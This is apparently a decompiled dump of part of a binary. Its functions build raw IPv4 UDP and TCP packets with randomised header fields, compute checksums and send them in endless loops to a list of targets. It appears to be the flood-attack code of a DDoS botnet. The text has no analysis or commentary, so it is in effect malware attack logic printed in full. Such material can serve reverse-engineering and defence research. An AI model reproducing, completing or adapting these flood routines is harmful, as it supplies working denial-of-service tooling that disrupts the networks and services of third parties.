              puVar20[3] = local_70;
              uVar33 = local_54 ^ local_60;
              *puVar20 = local_70;
              local_54 = uVar33 ^ (uVar23 << 0x11 | local_68 >> 0xf);
              uVar28 = local_68 ^ local_64;
              uVar21 = uVar23 ^ local_5c;
              uVar23 = uVar33 ^ uVar23;
              local_60 = uVar21 ^ local_60;
              local_5c = uVar28 << 0xd | uVar21 >> 0x13;
              local_64 = uVar21 << 0xd | uVar28 >> 0x13;
              uVar28 = uVar28 ^ uVar19;
              uVar19 = local_58 ^ uVar19;
              local_58 = uVar19 ^ local_68 << 0x11;
              local_68 = uVar19 ^ local_68;
            }
            *(uint *)(puVar8 + 8) = local_70;
            puVar8[2] = (short)local_64 + (short)uVar28;
            local_64 = local_68 ^ local_64;
            local_5c = uVar23 ^ local_5c;
            uVar33 = local_5c << 0xd | local_64 >> 0x13;
            uVar26 = local_64 << 0xd | local_5c >> 0x13;
            uVar21 = local_5c ^ local_60;
            local_64 = local_64 ^ uVar28;
            uVar36 = local_54 ^ local_60 ^ uVar23;
            local_5c = local_54 ^ local_60 ^ (uVar23 << 0x11 | local_68 >> 0xf);
            local_60 = local_58 ^ uVar28 ^ local_68 << 0x11;
            local_68 = local_58 ^ uVar28 ^ local_68;
            DAT_00086868 = local_64;
            DAT_0008686c = uVar21;
            DAT_00086870 = local_68;
            DAT_00086874 = uVar36;
            DAT_00086878 = local_60;
            DAT_0008687c = local_5c;
            DAT_00086880 = uVar33;
            DAT_00086884 = uVar26;
            uVar9 = FUN_0005d1a8(local_50 + 0x1c);
            puVar8[1] = (short)uVar9;
            uVar19 = uVar29;
            local_58 = uVar21;
            local_54 = uVar26;
            if (uVar29 == 0) {
              uVar23 = local_68 ^ uVar33;
              uVar26 = uVar36 ^ uVar26;
              DAT_00086880 = uVar26 << 0xd | uVar23 >> 0x13;
              DAT_00086884 = uVar23 << 0xd | uVar26 >> 0x13;
              uVar19 = uVar36 << 0x11;
              uVar36 = local_5c ^ uVar21 ^ uVar36;
              DAT_0008687c = local_5c ^ uVar21 ^ (uVar19 | local_68 >> 0xf);
              DAT_00086868 = uVar23 ^ local_64;
              DAT_0008686c = uVar26 ^ uVar21;
              DAT_00086878 = local_60 ^ local_64 ^ local_68 << 0x11;
              local_68 = local_60 ^ local_64 ^ local_68;
              uVar19 = uVar33 + local_64 & 0xffff;
              uVar33 = DAT_00086880;
              local_64 = DAT_00086868;
              DAT_00086870 = local_68;
              DAT_00086874 = uVar36;
              local_60 = DAT_00086878;
              local_5c = DAT_0008687c;
              local_58 = DAT_0008686c;
              local_54 = DAT_00086884;
            }
            uVar3 = FUN_0005d1a8(uVar19);
            puVar8[10] = uVar3;
            uVar19 = uVar25;
            if (uVar25 == 0) {
              uVar19 = local_68 ^ uVar33;
              DAT_00086878 = local_60 ^ local_64 ^ local_68 << 0x11;
              DAT_00086870 = local_60 ^ local_64 ^ local_68;
              DAT_00086868 = uVar19 ^ local_64;
              DAT_0008687c = local_5c ^ local_58 ^ (uVar36 << 0x11 | local_68 >> 0xf);
              DAT_00086874 = local_5c ^ local_58 ^ uVar36;
              uVar36 = uVar36 ^ local_54;
              DAT_0008686c = uVar36 ^ local_58;
              DAT_00086884 = uVar19 << 0xd | uVar36 >> 0x13;
              DAT_00086880 = uVar36 << 0xd | uVar19 >> 0x13;
              uVar19 = uVar33 + local_64 & 0xffff;
            }
            uVar4 = FUN_0005d1a8(uVar19);
            puVar8[0xb] = uVar4;
            iVar7 = FUN_0005d1a8(local_50 + 8);
            puVar8[0xc] = (short)iVar7;
            puVar8[0xd] = 0;
            puVar8[5] = 0;
            iVar34 = FUN_0005d280(*puVar8);
            iVar35 = FUN_0005d280(puVar8[1]);
            iVar11 = FUN_0005d280(puVar8[2]);
            iVar12 = FUN_0005d280(puVar8[3]);
            iVar13 = FUN_0005d280(puVar8[4]);
            iVar14 = FUN_0005d280(puVar8[5]);
            iVar15 = FUN_0005d280(puVar8[6]);
            iVar16 = FUN_0005d280(puVar8[7]);
            iVar17 = FUN_0005d280(puVar8[8]);
            iVar18 = FUN_0005d280(puVar8[9]);
            uVar19 = iVar34 + iVar35 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar19) {
              do {
                uVar19 = (uVar19 >> 0x10) + (uVar19 & 0xffff);
              } while (uVar19 >> 0x10 != 0);
            }
            puVar8[5] = ~(ushort)uVar19;
            uVar23 = *(uint *)(puVar8 + 6);
            iVar34 = 0;
            uVar19 = local_50 + 10;
            puVar30 = puVar8 + 10;
            do {
              uVar28 = uVar19;
              puVar31 = puVar30 + 1;
              iVar34 = iVar34 + (uint)*puVar30;
              uVar19 = uVar28 - 2;
              puVar30 = puVar31;
            } while (3 < uVar19);
            if (uVar28 == 5) {
              iVar34 = iVar34 + (uint)(byte)*puVar31;
            }
            iVar35 = FUN_0005d1a8(*(undefined1 *)((int)puVar8 + 9));
            uVar19 = iVar7 + (uVar23 >> 0x10) + (uVar23 & 0xffff) + (local_70 >> 0x10) +
                     (local_70 & 0xffff) + iVar34 + iVar35;
            if (0xffff < uVar19) {
              do {
                uVar19 = (uVar19 >> 0x10) + (uVar19 & 0xffff);
              } while (uVar19 >> 0x10 != 0);
            }
            puVar8[0xd] = ~(ushort)uVar19;
            uVar9 = FUN_0005d280(uVar9);
            FUN_0005d31c(iVar6,puVar8,uVar9,0,puVar20 + 2,0x10);
            iVar7 = *(int *)(param_1 + 0xc);
            local_6c = local_6c + 1;
          } while (local_6c < iVar7);
        }
        if (iVar32 != 0) {
          FUN_000630b0(iVar32);
          iVar7 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar6);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00042160 @ 00042160
// ---------------------------------------------------------

void FUN_00042160(int param_1)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  ushort uVar3;
  undefined2 uVar4;
  undefined4 *puVar5;
  int iVar6;
  undefined2 *puVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  uint uVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  ushort *puVar19;
  byte bVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  uint uVar24;
  uint uVar25;
  char *pcVar26;
  int extraout_r2;
  uint uVar27;
  uint uVar28;
  uint *puVar29;
  uint uVar30;
  uint uVar31;
  char *pcVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  uint uVar40;
  int iVar41;
  uint uVar42;
  ushort *puVar43;
  undefined4 *puVar44;
  uint uVar45;
  int iVar46;
  uint uVar47;
  uint uVar48;
  bool bVar49;
  undefined1 auVar50 [16];
  undefined8 uVar51;
  int local_94;
  uint local_78;
  uint local_74;
  uint local_6c;
  uint local_50;
  uint local_4c;
  uint local_40;
  uint local_3c;
  uint local_34;
  uint local_2c;
  undefined4 local_28;
  
  pcVar32 = *(char **)(param_1 + 0x18);
  if (pcVar32 == (char *)0x0) {
    iVar21 = 0;
    local_6c = 0;
    local_50 = 0;
    local_78 = 0;
    local_74 = 0;
  }
  else {
    iVar21 = 0;
    local_78 = 0;
    local_74 = 0;
    pcVar26 = pcVar32;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar26 == '\0') {
          if (*(undefined2 **)(pcVar32 + iVar21 * 0xc + 4) != (undefined2 *)0x0) {
            local_74 = FUN_0005d280(**(undefined2 **)(pcVar32 + iVar21 * 0xc + 4));
            goto LAB_000421fc;
          }
          break;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
      local_74 = 0;
    }
LAB_000421fc:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar21 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x01') {
          if (*(undefined2 **)(pcVar32 + iVar21 * 0xc + 4) != (undefined2 *)0x0) {
            local_78 = FUN_0005d280(**(undefined2 **)(pcVar32 + iVar21 * 0xc + 4));
            goto LAB_00042254;
          }
          break;
        }
        iVar21 = iVar21 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar21);
      local_78 = 0;
    }
LAB_00042254:
    iVar22 = 0;
    iVar21 = 0;
    pcVar26 = pcVar32;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_000422ac:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      do {
        if (*pcVar26 == '\t') {
          if (*(undefined4 **)(pcVar32 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            iVar21 = FUN_0005d278(**(undefined4 **)(pcVar32 + iVar22 * 0xc + 4));
            goto LAB_000422ac;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      iVar21 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x06') {
          local_6c = *(uint *)(pcVar32 + iVar23 * 0xc + 4);
          local_50 = *(uint *)(pcVar32 + iVar23 * 0xc + 8);
          goto joined_r0x00042334;
        }
        iVar23 = iVar23 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar22 != iVar23);
    }
    local_50 = 0;
    local_6c = 0;
joined_r0x00042334:
    if (((param_1 != 0) && (pcVar32 != (char *)0x0)) && (0 < *(int *)(param_1 + 0x10))) {
      iVar22 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\x0e') {
          iVar23 = *(int *)(pcVar32 + iVar22 * 0xc + 4);
          if ((iVar23 != 0) && (uVar45 = *(uint *)(pcVar32 + iVar22 * 0xc + 8), 1 < uVar45)) {
            puVar5 = (undefined4 *)thunk_FUN_0005b8cc(uVar45);
            if (puVar5 == (undefined4 *)0x0) {
              uVar34 = 0;
              puVar44 = (undefined4 *)0x0;
              goto LAB_000423e8;
            }
            FUN_00036ed0(puVar5,iVar23,uVar45);
            if (3 < uVar45) {
              uVar34 = FUN_0005d278(*puVar5);
              puVar44 = (undefined4 *)FUN_0005aa20(uVar34,4);
              puVar1 = puVar5;
              uVar38 = uVar34;
              puVar2 = puVar44;
              if (puVar44 != (undefined4 *)0x0) goto joined_r0x00042dd8;
              goto LAB_00042e44;
            }
            uVar34 = 0;
            puVar44 = (undefined4 *)FUN_0005aa20(0,4);
            goto LAB_00042e48;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
    }
  }
  uVar34 = 0;
  puVar44 = (undefined4 *)0x0;
LAB_000423e8:
  pcVar32 = *(char **)(param_1 + 0x18);
  uVar45 = 0;
  if (pcVar32 != (char *)0x0) {
    uVar38 = 0;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_00042454:
      iVar22 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar22 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\a') {
          if (*(undefined4 **)(pcVar32 + iVar22 * 0xc + 4) != (undefined4 *)0x0) {
            uVar38 = FUN_0005d278(**(undefined4 **)(pcVar32 + iVar22 * 0xc + 4));
            goto LAB_00042454;
          }
          break;
        }
        iVar22 = iVar22 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar22);
      uVar38 = 0;
      iVar22 = *(int *)(param_1 + 0x10);
    }
    uVar45 = 0;
    if (0 < iVar22) {
      iVar23 = 0;
      pcVar26 = pcVar32;
      do {
        if (*pcVar26 == '\b') {
          uVar45 = 0;
          if (((*(undefined4 **)(pcVar32 + iVar23 * 0xc + 4) != (undefined4 *)0x0) &&
              (uVar24 = FUN_0005d278(**(undefined4 **)(pcVar32 + iVar23 * 0xc + 4)), uVar38 < uVar24
              )) && ((uVar38 != 0 && (uVar24 = uVar24 + 1, uVar45 = uVar38, uVar38 < uVar24)))) {
            uVar27 = DAT_00086878 ^ DAT_00086868;
            uVar37 = DAT_0008687c ^ DAT_0008686c;
            DAT_00086878 = uVar27 ^ DAT_00086870 << 0x11;
            uVar35 = DAT_00086870 ^ DAT_00086880;
            uVar45 = DAT_00086874 ^ DAT_00086884;
            DAT_0008687c = uVar37 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            bVar49 = CARRY4(DAT_00086880,DAT_00086868);
            iVar23 = DAT_00086880 + DAT_00086868;
            iVar22 = DAT_00086884 + DAT_0008686c;
            DAT_00086868 = uVar35 ^ DAT_00086868;
            DAT_0008686c = uVar45 ^ DAT_0008686c;
            DAT_00086870 = uVar27 ^ DAT_00086870;
            DAT_00086874 = uVar37 ^ DAT_00086874;
            DAT_00086880 = uVar45 << 0xd | uVar35 >> 0x13;
            DAT_00086884 = uVar35 << 0xd | uVar45 >> 0x13;
            FUN_00037430(iVar23,iVar22 + (uint)bVar49,(uVar24 - uVar38) + 1,
                         (uint)(0xfffffffe < uVar24 - uVar38) - (uint)(uVar24 < uVar38));
            uVar45 = uVar38 + extraout_r2;
          }
          goto LAB_000425b4;
        }
        iVar23 = iVar23 + 1;
        pcVar26 = pcVar26 + 0xc;
      } while (iVar22 != iVar23);
      uVar45 = 0;
    }
  }
LAB_000425b4:
  uVar38 = local_50;
  if (local_50 != 0) {
    uVar38 = local_6c;
  }
  if ((((local_50 != 0 && uVar38 != 0) && (uVar34 != 0 && puVar44 != (undefined4 *)0x0)) &&
      (iVar22 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4), iVar22 != 0)) &&
     (iVar23 = FUN_0005d44c(2,3,0x11), iVar23 != -1)) {
    local_28 = 1;
    iVar6 = FUN_0005d34c(iVar23,0,3,&local_28,4);
    if (iVar6 != -1) {
      iVar6 = *(int *)(param_1 + 0xc);
      if (0 < iVar6) {
        iVar41 = 0;
        uVar38 = 0;
        do {
          iVar46 = *(int *)(param_1 + 0x14);
          puVar7 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar22 + uVar38 * 4) = puVar7;
          FUN_00061140(puVar7 + 1,0,0x5e4);
          iVar6 = uVar38 - (uVar38 / uVar34) * uVar34;
          puVar7[4] = 0x1140;
          *puVar7 = 0x45;
          uVar38 = uVar38 + 1;
          *(undefined4 *)(puVar7 + 8) = puVar44[iVar6];
          uVar24 = DAT_00086870;
          puVar7[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar37 = DAT_00086870 ^ DAT_00086880;
          uVar35 = DAT_00086874 ^ DAT_00086884;
          uVar27 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar27 ^ DAT_00086870 << 0x11;
          uVar47 = DAT_0008687c ^ DAT_0008686c;
          DAT_00086868 = uVar37 ^ DAT_00086868;
          DAT_0008686c = uVar35 ^ DAT_0008686c;
          DAT_00086870 = uVar27 ^ DAT_00086870;
          *(undefined4 *)(puVar7 + 6) = *(undefined4 *)(iVar46 + iVar41);
          uVar27 = uVar47 ^ DAT_00086874;
          DAT_00086880 = uVar35 << 0xd | uVar37 >> 0x13;
          DAT_0008687c = uVar47 ^ (DAT_00086874 << 0x11 | uVar24 >> 0xf);
          DAT_00086884 = uVar37 << 0xd | uVar35 >> 0x13;
          iVar41 = iVar41 + 0x18;
          iVar6 = *(int *)(param_1 + 0xc);
          DAT_00086874 = uVar27;
        } while ((int)uVar38 < iVar6);
      }
      uVar35 = local_50 + 8;
      uVar38 = (local_50 + 6 >> 1) + 1;
      uVar24 = uVar38 & 0xfffffffc;
      uVar27 = uVar35 + uVar24 * -2;
      local_94 = 0;
      do {
        if (0 < iVar6) {
          uVar8 = FUN_0005d1a8(local_50 + 0x1c & 0xffff);
          iVar6 = FUN_0005d1a8(uVar35 & 0xffff);
          uVar9 = FUN_0005d280(uVar8);
          uVar37 = 0;
          do {
            uVar30 = DAT_00086880;
            uVar25 = DAT_00086878;
            uVar10 = DAT_00086874;
            uVar36 = DAT_00086870;
            uVar28 = DAT_0008686c;
            uVar47 = DAT_00086868;
            puVar7 = *(undefined2 **)(iVar22 + uVar37 * 4);
            puVar29 = (uint *)(*(int *)(param_1 + 0x14) + uVar37 * 0x18);
            local_34 = DAT_00086878;
            local_2c = DAT_0008687c;
            if ((char)puVar29[1] == ' ') {
              local_3c = DAT_00086880;
              local_4c = DAT_00086868;
              local_40 = DAT_00086884;
              uVar39 = DAT_00086874;
              uVar42 = DAT_0008686c;
            }
            else {
              uVar42 = DAT_00086874 ^ DAT_00086884;
              uVar39 = DAT_0008687c ^ DAT_0008686c;
              local_4c = DAT_00086870 ^ DAT_00086880;
              local_2c = uVar39 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
              local_3c = uVar42 << 0xd | local_4c >> 0x13;
              local_40 = local_4c << 0xd | uVar42 >> 0x13;
              bVar20 = 0x20 - (char)puVar29[1];
              uVar40 = FUN_0005d1a0(-1 << (uint)bVar20);
              local_4c = local_4c ^ uVar47;
              uVar42 = uVar42 ^ uVar28;
              local_34 = uVar25 ^ uVar47 ^ uVar36 << 0x11;
              uVar36 = uVar25 ^ uVar47 ^ uVar36;
              uVar39 = uVar39 ^ uVar10;
              uVar28 = puVar29[3];
              DAT_00086868 = local_4c;
              DAT_0008686c = uVar42;
              DAT_00086870 = uVar36;
              DAT_00086874 = uVar39;
              DAT_00086878 = local_34;
              DAT_0008687c = local_2c;
              DAT_00086880 = local_3c;
              DAT_00086884 = local_40;
              uVar47 = FUN_0005d1a0(uVar30 + uVar47 & ~(-1 << (uint)bVar20));
              uVar47 = uVar47 | uVar28 & uVar40;
              puVar29[3] = uVar47;
              *puVar29 = uVar47;
            }
            puVar43 = puVar7 + 10;
            puVar7[2] = (short)local_3c + (short)local_4c;
            uVar10 = puVar44[uVar37 - (uVar37 / uVar34) * uVar34];
            *(uint *)(puVar7 + 8) = uVar10;
            uVar25 = *puVar29;
            uVar30 = uVar36 ^ local_3c;
            *(uint *)(puVar7 + 6) = uVar25;
            puVar7[1] = (short)uVar8;
            uVar33 = local_2c ^ uVar42 ^ (uVar39 << 0x11 | uVar36 >> 0xf);
            local_40 = uVar39 ^ local_40;
            uVar40 = uVar30 << 0xd | local_40 >> 0x13;
            uVar39 = local_2c ^ uVar42 ^ uVar39;
            local_3c = local_40 << 0xd | uVar30 >> 0x13;
            local_40 = local_40 ^ uVar42;
            uVar28 = local_34 ^ local_4c ^ uVar36;
            local_2c = local_34 ^ local_4c ^ uVar36 << 0x11;
            uVar30 = uVar30 ^ local_4c;
            uVar47 = local_78;
            local_34 = uVar33;
            if (local_78 == 0) {
              uVar31 = uVar39 ^ uVar40;
              uVar48 = uVar28 ^ local_3c;
              uVar47 = local_3c + uVar30;
              local_3c = uVar31 << 0xd | uVar48 >> 0x13;
              uVar40 = uVar48 << 0xd | uVar31 >> 0x13;
              uVar36 = uVar39 << 0x11;
              uVar42 = uVar28 >> 0xf;
              uVar33 = uVar33 ^ local_40;
              local_40 = uVar31 ^ local_40;
              uVar39 = uVar33 ^ uVar39;
              uVar31 = local_2c ^ uVar30;
              uVar30 = uVar48 ^ uVar30;
              local_2c = uVar31 ^ uVar28 << 0x11;
              uVar47 = uVar47 & 0xffff;
              uVar28 = uVar31 ^ uVar28;
              local_34 = uVar33 ^ (uVar36 | uVar42);
            }
            DAT_00086868 = uVar30;
            DAT_0008686c = local_40;
            DAT_00086870 = uVar28;
            DAT_00086874 = uVar39;
            DAT_00086878 = local_2c;
            DAT_0008687c = local_34;
            DAT_00086880 = local_3c;
            DAT_00086884 = uVar40;
            uVar3 = FUN_0005d1a8(uVar47);
            *puVar43 = uVar3;
            uVar47 = local_74;
            if (local_74 == 0) {
              uVar47 = uVar28 ^ local_3c;
              DAT_00086878 = local_2c ^ uVar30 ^ uVar28 << 0x11;
              DAT_00086870 = local_2c ^ uVar30 ^ uVar28;
              uVar40 = uVar39 ^ uVar40;
              DAT_0008687c = local_34 ^ local_40 ^ (uVar39 << 0x11 | uVar28 >> 0xf);
              DAT_00086874 = local_34 ^ local_40 ^ uVar39;
              DAT_00086868 = uVar47 ^ uVar30;
              DAT_0008686c = uVar40 ^ local_40;
              DAT_00086884 = uVar47 << 0xd | uVar40 >> 0x13;
              DAT_00086880 = uVar40 << 0xd | uVar47 >> 0x13;
              uVar47 = local_3c + uVar30 & 0xffff;
            }
            uVar4 = FUN_0005d1a8(uVar47);
            puVar7[0xb] = uVar4;
            puVar7[0xc] = (short)iVar6;
            FUN_00036ed0(puVar7 + 0xe,local_6c,local_50);
            puVar7[5] = 0;
            iVar41 = FUN_0005d280(*puVar7);
            iVar46 = FUN_0005d280(puVar7[1]);
            iVar11 = FUN_0005d280(puVar7[2]);
            iVar12 = FUN_0005d280(puVar7[3]);
            iVar13 = FUN_0005d280(puVar7[4]);
            iVar14 = FUN_0005d280(puVar7[5]);
            iVar15 = FUN_0005d280(puVar7[6]);
            iVar16 = FUN_0005d280(puVar7[7]);
            iVar17 = FUN_0005d280(puVar7[8]);
            iVar18 = FUN_0005d280(puVar7[9]);
            uVar47 = iVar41 + iVar46 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar47) {
              do {
                uVar47 = (uVar47 >> 0x10) + (uVar47 & 0xffff);
              } while (uVar47 >> 0x10 != 0);
            }
            iVar41 = 0;
            uVar47 = ~uVar47;
            puVar7[0xd] = 0;
            puVar7[5] = (short)uVar47;
            uVar28 = uVar35;
            if (1 < (int)uVar35) {
              puVar19 = puVar43;
              if (local_50 < 0xfffffffa) {
                auVar50 = ZEXT816(0);
                uVar47 = uVar24;
                do {
                  uVar51 = *(undefined8 *)puVar19;
                  puVar19 = puVar19 + 4;
                  uVar47 = uVar47 - 4;
                  auVar50 = VectorAdd(auVar50,uVar51,2,1);
                } while (uVar47 != 0);
                uVar51 = VectorAdd(auVar50._0_8_,auVar50._8_8_,4);
                iVar41 = (int)uVar51 + (int)((ulonglong)uVar51 >> 0x20);
                puVar43 = puVar43 + uVar24;
                uVar47 = uVar27;
                uVar28 = uVar27;
                puVar19 = puVar43;
                if (uVar38 == uVar24) goto LAB_00042d1c;
              }
              do {
                puVar43 = puVar19 + 1;
                iVar41 = iVar41 + (uint)*puVar19;
                uVar47 = uVar28 - 2;
                bVar49 = 3 < uVar28;
                uVar28 = uVar47;
                puVar19 = puVar43;
              } while (bVar49);
            }
LAB_00042d1c:
            if (uVar28 == 1) {
              uVar47 = (uint)(byte)*puVar43;
            }
            if (uVar28 == 1) {
              iVar41 = iVar41 + uVar47;
            }
            iVar46 = FUN_0005d1a8(*(undefined1 *)((int)puVar7 + 9));
            uVar47 = iVar6 + (uVar25 >> 0x10) + (uVar25 & 0xffff) + (uVar10 >> 0x10) +
                     (uVar10 & 0xffff) + iVar41 + iVar46;
            if (0xffff < uVar47) {
              do {
                uVar47 = (uVar47 >> 0x10) + (uVar47 & 0xffff);
              } while (uVar47 >> 0x10 != 0);
            }
            puVar7[0xd] = ~(ushort)uVar47;
            FUN_0005d31c(iVar23,puVar7,uVar9,0,puVar29 + 2,0x10);
            uVar37 = uVar37 + 1;
          } while ((int)uVar37 < *(int *)(param_1 + 0xc));
        }
        if ((uVar45 != 0) && (local_94 = local_94 + 1, (int)uVar45 <= local_94)) {
          FUN_00063064(1);
          local_94 = 0;
        }
        if (iVar21 != 0) {
          FUN_000630b0(iVar21);
        }
        iVar6 = *(int *)(param_1 + 0xc);
      } while( true );
    }
    FUN_00062d9c(iVar23);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
joined_r0x00042dd8:
  if (uVar38 != 0) {
    uVar45 = uVar45 - 4;
    if (3 < uVar45) goto code_r0x00042df4;
    thunk_FUN_0005ae1c(puVar44);
LAB_00042e44:
    puVar44 = (undefined4 *)0x0;
  }
  goto LAB_00042e48;
code_r0x00042df4:
  uVar8 = FUN_0005d278(puVar1[1]);
  *puVar2 = uVar8;
  puVar1 = puVar1 + 1;
  uVar38 = uVar38 - 1;
  puVar2 = puVar2 + 1;
  goto joined_r0x00042dd8;
LAB_00042e48:
  thunk_FUN_0005ae1c(puVar5);
  goto LAB_000423e8;
}

// ---------------------------------------------------------
// Function: FUN_0003da60 @ 0003da60
// ---------------------------------------------------------

void FUN_0003da60(int param_1)

{
  undefined2 uVar1;
  int iVar2;
  uint uVar3;
  undefined2 *puVar4;
  undefined4 uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  undefined8 *puVar17;
  int iVar18;
  int iVar19;
  uint uVar20;
  uint uVar21;
  char *pcVar22;
  undefined8 *puVar23;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  uint uVar27;
  char *pcVar28;
  ushort *puVar29;
  ushort *puVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  int iVar36;
  uint uVar37;
  int *piVar38;
  undefined1 auVar39 [16];
  undefined8 uVar40;
  uint local_60;
  uint local_58;
  uint local_54;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  undefined4 local_34;
  int local_30;
  int local_2c;
  
  pcVar28 = *(char **)(param_1 + 0x18);
  if (pcVar28 == (char *)0x0) {
    uVar33 = 0;
    local_40 = 0x520;
    uVar31 = 0;
    goto LAB_0003dbb8;
  }
  uVar33 = 0;
  uVar31 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_0003dae4:
    iVar18 = *(int *)(param_1 + 0x10);
    if (iVar18 < 1) goto LAB_0003db48;
LAB_0003db04:
    iVar19 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\x01') {
        if (*(undefined2 **)(pcVar28 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          uVar33 = FUN_0005d280(**(undefined2 **)(pcVar28 + iVar19 * 0xc + 4));
          goto LAB_0003db48;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (iVar18 != iVar19);
    uVar33 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
  }
  else {
    iVar18 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\0') {
        if (*(undefined2 **)(pcVar28 + iVar18 * 0xc + 4) != (undefined2 *)0x0) {
          uVar31 = FUN_0005d280(**(undefined2 **)(pcVar28 + iVar18 * 0xc + 4));
          goto LAB_0003dae4;
        }
        break;
      }
      iVar18 = iVar18 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar18);
    uVar31 = 0;
    iVar18 = *(int *)(param_1 + 0x10);
    if (0 < iVar18) goto LAB_0003db04;
LAB_0003db48:
    iVar18 = *(int *)(param_1 + 0x10);
  }
  if (iVar18 < 1) {
    local_40 = 0x520;
  }
  else {
    local_40 = 0x520;
    iVar19 = 0;
    pcVar22 = pcVar28;
    do {
      if (*pcVar22 == '\x02') {
        if (*(undefined2 **)(pcVar28 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_40 = FUN_0005d280(**(undefined2 **)(pcVar28 + iVar19 * 0xc + 4));
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar22 = pcVar22 + 0xc;
    } while (iVar18 != iVar19);
  }
LAB_0003dbb8:
  iVar18 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar18 != 0) && (iVar19 = FUN_0005d44c(2,3,6), iVar19 != -1)) {
    local_34 = 1;
    iVar2 = FUN_0005d34c(iVar19,0,3,&local_34,4);
    if (iVar2 != -1) {
      iVar2 = *(int *)(param_1 + 0xc);
      if (0 < iVar2) {
        uVar3 = (local_40 + 0x12 >> 1) + 1;
        uVar34 = uVar3 & 0xfffffffc;
        iVar36 = 0;
        do {
          iVar2 = *(int *)(param_1 + 0x14);
          puVar4 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar18 + iVar36 * 4) = puVar4;
          FUN_00061140(puVar4 + 5,0,0x5dc);
          puVar4[4] = 0x640;
          *puVar4 = 0x45;
          puVar4[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar26 = DAT_00086870 ^ DAT_00086880;
          uVar32 = DAT_00086874 ^ DAT_00086884;
          uVar20 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar20 ^ DAT_00086870 << 0x11;
          DAT_00086880 = uVar32 << 0xd | uVar26 >> 0x13;
          DAT_00086884 = uVar26 << 0xd | uVar32 >> 0x13;
          uVar6 = DAT_00086874 << 0x11;
          DAT_00086874 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
          DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^ (uVar6 | DAT_00086870 >> 0xf);
          DAT_00086868 = uVar26 ^ DAT_00086868;
          DAT_0008686c = uVar32 ^ DAT_0008686c;
          DAT_00086870 = uVar20 ^ DAT_00086870;
          uVar1 = FUN_0005d1a8(local_40 + 0x28 & 0xffff);
          puVar4[1] = uVar1;
          puVar4[3] = 0;
          uVar5 = FUN_00051bac();
          *(undefined4 *)(puVar4 + 6) = uVar5;
          local_3c = DAT_00086870;
          local_44 = DAT_0008686c;
          *(undefined4 *)(puVar4 + 8) = *(undefined4 *)(iVar2 + iVar36 * 0x18);
          puVar23 = (undefined8 *)(puVar4 + 10);
